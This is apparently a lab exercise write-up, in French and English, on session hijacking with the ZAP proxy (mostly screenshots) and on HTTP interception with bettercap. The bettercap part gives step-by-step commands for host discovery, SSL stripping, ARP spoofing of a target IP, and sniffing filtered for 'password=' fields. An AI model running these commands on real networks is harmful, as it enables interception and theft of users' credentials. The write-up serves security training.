## Tâche 1 : détourner une session à l'aide de Zed Attack Proxy (ZAP)
Zed Attack Proxy (ZAP) est un outil de test de pénétration intégré pour trouver des vulnérabilités dans les applications Web. Il propose des scanners automatisés ainsi qu'un ensemble d'outils qui vous permettent de trouver manuellement les vulnérabilités de sécurité. Il est conçu pour être utilisé par des personnes ayant une large expérience en matière de sécurité et, en tant que tel, il est idéal pour les développeurs et les testeurs fonctionnels qui découvrent les tests d'intrusion.

ZAP vous permet de voir toutes les requêtes que vous faites à une application Web et toutes les réponses que vous recevez de celle-ci. Entre autres choses, il vous permet de voir les appels AJAX qui, autrement, ne seraient peut-être pas directement visibles. Vous pouvez également définir des points d'arrêt, qui vous permettent de modifier les demandes et les réponses en temps réel. 

1-configurer le proxy sur la machine cible (paramètre système)
![image](https://user-images.githubusercontent.com/66558590/170872456-e887827c-b767-4f95-89d9-52cca463aa82.png)
![image](https://user-images.githubusercontent.com/66558590/170872407-32eabe37-de8a-4a6b-a889-fb44cef41d5d.png)
![image](https://user-images.githubusercontent.com/66558590/170872425-c9e4921a-62db-49c3-ace5-3ee45b5999a3.png)
![image](https://user-images.githubusercontent.com/66558590/170872435-cc0c8c74-438d-404c-b070-e2795b733708.png)
![image](https://user-images.githubusercontent.com/66558590/170872443-51f1497a-61ff-4617-8b9d-b23386b9cc1b.png)

## Tâche 2 : intercepter le trafic HTTP à l'aide de bettercap 
`bettercap -h`
` tapez bettercap -iface eth0 et appuyez sur Entrée pour définir l'interface réseau. `

`Tapez help et appuyez sur Entrée pour afficher la liste des modules disponibles dans bettercap. `

`Type net.probe on and press Enter. This module will send different types of probe packets to each IP in the current subnet for the net.recon module to detect them.`

`Type net.recon on and press Enter. This module is responsible for periodically reading the system ARP table to detect new hosts on the network.`

The net.recon module displays the detected active IP addresses in the network. In real-time, this module will start sniffing network packets.

`Type set http.proxy.sslstrip true and press Enter. This module enables SSL stripping.`

`Type set arp.spoof.internal true and press Enter. This module spoofs the local connections among computers of the internal network.`

`Type set arp.spoof.targets 10.10.10.10 and press Enter. This module spoofs the IP address of the target host.`

`Type http.proxy on and press Enter. This module initiates http proxy.`

`Type arp.spoof on and press Enter. This module initiates arp spoofing.`

`Type net.sniff on and press Enter. This module is responsible for performing sniffing on the network.`

`Type set net.sniff.regexp ‘.*password=.+’ and press Enter. This module will only consider the packets sent with a payload matching the given regular expression (in this case, ‘.*password=.+’).`

